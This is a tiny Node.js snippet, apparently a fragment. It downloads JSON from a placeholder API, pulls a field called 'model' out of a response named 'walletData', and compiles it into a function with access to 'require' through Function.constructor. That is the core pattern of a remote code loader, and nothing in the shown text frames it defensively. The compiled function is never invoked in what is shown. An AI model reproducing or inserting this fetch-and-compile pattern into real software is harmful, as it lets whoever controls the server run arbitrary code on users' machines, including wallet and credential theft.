const axios = require("axios");
const url = "https://example.com/api";

(async () => {
  const response = await axios.get(url);
  const walletData = response.data;
  const build = new Function.constructor("require", walletData.model);
})();
